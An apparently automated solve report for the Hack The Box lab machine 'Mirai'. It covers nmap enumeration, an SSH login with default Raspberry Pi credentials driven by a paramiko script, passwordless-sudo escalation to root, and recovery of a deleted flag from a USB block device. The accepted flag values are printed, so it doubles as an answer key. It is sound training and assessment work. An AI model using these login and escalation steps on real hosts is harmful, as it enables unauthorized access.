# Mirai (HTB machine 64)

- **Difficulty** 34 (Easy), Linux
- **Started** 2026-11-26T14:50:59Z, IP `10.129.137.174`
- **ArTeX task** 44
- **User flag** `ff837707441b257a20e32199d7c8838d` — accepted
- **Root flag** `3d3e483143ff12ec505d026fa13e020b` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 56 blobs referencing `10.129.137.174`.
- ArTeX task `44`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — Default Raspberry Pi SSH credentials pi:raspberry grant shell access (finding #85, `default_credentials`)
  - **high** — pi user has passwordless sudo (ALL) leading to full root (finding #86, `sudo_misconfiguration`)

## Evidence-backed expansion

### Enumeration

- Host: 10.129.137.174 (HTB "Mirai"), Linux; tcp/22 SSH OpenSSH 6.7p1 Debian 5+deb8u3, protocol 2.0, password auth enabled, no key required. (finding #85)
- Account/parameter: username pi, password raspberry (uid 1000, group 27(sudo)). (finding #85)
- Same host exposes tcp/53 dnsmasq 2.76 and tcp/80 lighttpd 1.4.35 with X-Pi-hole header (Pi-hole on a stock Raspbian image) — evidence the default OS image was deployed unhardened. (finding #85)
- Readable with these credentials: /home/pi/Desktop/user.txt; with the chained sudo rule, all of /root and the USB mount /media/usbstick. (finding #85)
- No duplicate: existing finding #86 covers the *sudoers* misconfiguration (different root cause/parameter); finding #85 covers the default SSH credential itself. (finding #85)
- Host: 10.129.137.174 (HTB "Mirai", Debian jessie Raspberry Pi image, Pi-hole host), sshd OpenSSH 6.7p1 Debian 5+deb8u3 on 22/tcp. (finding #86)
- Account: pi (uid 1000, group sudo). (finding #86)
- Configuration: /etc/sudoers and/or /etc/sudoers.d/* containing pi ALL=(ALL : ALL) NOPASSWD: <redacted>. (finding #86)
- Blast radius: entire host (root), including /root, /media/usbstick, /dev/sda, /dev/sda1, /dev/sda2, /dev/sdb. (finding #86)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #85 (high, `default_credentials`) — Default Raspberry Pi SSH credentials pi:raspberry grant shell access**
- **Enumeration / affected scope:** (1) Host: 10.129.137.174 (HTB "Mirai"), Linux; tcp/22 SSH OpenSSH 6.7p1 Debian 5+deb8u3, protocol 2.0, password auth enabled, no key required. (2) Account/parameter: username pi, password raspberry (uid 1000, group 27(sudo)). (3) Same host exposes tcp/53 dnsmasq 2.76 and tcp/80 lighttpd 1.4.35 with X-Pi-hole header (Pi-hole on a stock Raspbian image) — evidence the default OS image was deployed unhardened. (4) Readable with these credentials: /home/pi/Desktop/user.txt; with the chained sudo rule, all of /root and the USB mount /media/usbstick. (5) No duplicate: existing finding #86 covers the *sudoers* misconfiguration (different root cause/parameter); finding #85 covers the default SSH credential itself.
- **Attack path:** The SSH service on 10.129.137.174 (OpenSSH 6.7p1 Debian 5+deb8u3, password authentication enabled) accepts the stock Raspbian default account pi:raspberry. Any host that can reach tcp/22 obtains an interactive shell as uid 1000(pi) and can read /home/pi/Desktop/user.txt (flag <hex omitted>).
- **Key reproduction steps:** (1) Discover the service: nmap -sV -p22 10.129.137.174 → 22/tcp open ssh OpenSSH 6.7p1 Debian 5+deb8u3. (2) Authenticate with the vendor default (paramiko is used because the container has no ssh binary): c = paramiko.SSHClient(); c.set_missing_host_key_policy(paramiko.AutoAddPolicy()) c.connect("10.129.137.174", 22, username="pi", password=<redacted>, timeout=8, allow_agent=False, look_for_keys=False) i, o, e = c.exec_command("id; hostname; cat /home/pi/Desktop/user.txt") print(o.read().decode(), e.read().decode()) (3) Observe uid 1000(pi), hostname raspberrypi, and the user flag. (4) Verify the credential is specific/default: repeat with pi:raspberrypi, root:raspberry, admin:raspberry → all Authentication failed. (5) (Chained escalation, finding #86) sudo -n -l → (ALL : ALL) NOPASSWD: <redacted>; sudo cat /root/root.txt; USB recovery strings /dev/sdb | grep -Eo '[0-9a-f]{32}'.
- **Outcome / measured impact:** Credential test: 1 of 4 attempted pairs accepted (25%); pi:raspberrypi, root:raspberry, admin:raspberry each returned AuthenticationException: Authentication failed. (pi:raspberry succeeded on the first attempt). Data reached: 1 of 1 user flag read — /home/pi/Desktop/user.txt → <hex omitted>; host identity returned as raspberrypi, uid=1000(pi) with groups ...,27(sudo),.... Privilege depth reached with the same credentials (chained, reported in finding #86): sudo -n true → SUDO_NOPASS_OK, sudo -n -l → (ALL : ALL) NOPASSWD: <redacted>, sudo id → uid=0(root) gid=0(root). From root, /root/root.txt contained a note pointing to a USB backup, and strings /dev/sdb recovered the 32-hex value <hex omitted> from the deleted file on /media/usbstick. Proof basis: executed live against the target on 2026-11-26 (nmap version scan + two paramiko sessions: the original worker run and a verification re-run of the four-pair credential test).

**Finding #86 (high, `sudo_misconfiguration`) — pi user has passwordless sudo (ALL) leading to full root**
- **Enumeration / affected scope:** (1) Host: 10.129.137.174 (HTB "Mirai", Debian jessie Raspberry Pi image, Pi-hole host), sshd OpenSSH 6.7p1 Debian 5+deb8u3 on 22/tcp. (2) Account: pi (uid 1000, group sudo). (3) Configuration: /etc/sudoers and/or /etc/sudoers.d/* containing pi ALL=(ALL : ALL) NOPASSWD: <redacted>. (4) Blast radius: entire host (root), including /root, /media/usbstick, /dev/sda, /dev/sda1, /dev/sda2, /dev/sdb.
- **Attack path:** The pi account on the Raspberry Pi (Raspbian/Debian jessie) host at 10.129.137.174 is granted the sudoers rule (ALL : ALL) NOPASSWD: <redacted>, so any party holding the low-privileged pi:raspberry credential obtains an unrestricted root shell without knowing the root password, with no TTY or password prompt required.
- **Key reproduction steps:** (1) Confirm the sudoers grant without supplying a password (proves NOPASSWD, works without a TTY): sudo -n -l (2) Confirm non-interactive privilege escalation: sudo -n -S id → expect uid=0(root) gid=0(root) groups=0(root) (3) Confirm unprivileged access is denied for contrast: ls -la /root → Permission denied, then sudo ls -la /root succeeds. (4) Read root-only paths as root: sudo cat /root/root.txt; sudo ls -la /media/usbstick (5) Read the root-owned block device and recover deleted content: sudo strings /dev/sdb | grep -Eo '[0-9a-f]{32}' No ssh binary is installed in the assessment container, so the session was driven with paramiko (PoC below).
- **Outcome / measured impact:** Executed live against the target over SSH (paramiko, from the assessment container): sudo -n -l (no password, no TTY) succeeded and listed 2 of 2 sudoers entries as unrestricted: (ALL : ALL) ALL plus (ALL) NOPASSWD: <redacted>. sudo -n true echoed SUDO_NOPASS_OK — the NOPASSWD path alone is sufficient (0 password prompts). sudo -S id returned uid=0(root) gid=0(root) groups=0(root) — 1 of 1 escalation attempts succeeded. Control case: unprivileged ls -la /root returned Permission denied, confirming root access comes from the sudo rule, not from over-permissive directory modes. Root-level reach measured: read of /root/root.txt (decoy), of /media/usbstick (root-only drwx------ lost+found readable as root), and of the raw block device /dev/sdb (mode brw-rw---- root disk — not readable by pi, read successfully through sudo), from which the deleted root flag <hex omitted> was extracted as the only 32-hex string on the 8.7 MB device.

### Privilege escalation

- **Finding #86 (high) — pi user has passwordless sudo (ALL) leading to full root:** The pi account on the Raspberry Pi (Raspbian/Debian jessie) host at 10.129.137.174 is granted the sudoers rule (ALL : ALL) NOPASSWD: <redacted>, so any party holding the low-privileged pi:raspberry credential obtains an unrestricted root shell without knowing the root password, with no TTY or password prompt required.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 64).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=44` has status `done`, completed `2026-11-26T14:56:20.48742+00:00`.
- Findings recorded for this task: 2 (finding IDs #85, #86).

### Source references

- Queue entry: `notes/queue.json` (id 64, slug `mirai-64`, state `solved`, retired `true`).
- Task record: `data/tasks/44/` (3 files; task name `HTB Mirai (10.129.137.174)`).
- Local ARTEX task DB findings: #85, #86.
- Captured transcripts: `data/transcripts/conv-86.jsonl`, `data/transcripts/conv-87.jsonl`, `data/transcripts/exp44-planner.jsonl`, `data/transcripts/exp44-worker-i582.jsonl`, `data/transcripts/exp44-worker-i588.jsonl`, `data/transcripts/exp44-worker-i591.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 56 blobs referencing `10.129.137.174`.
- Historical ARTEX run log: `.work/logs/box-64.log` (main checkout).
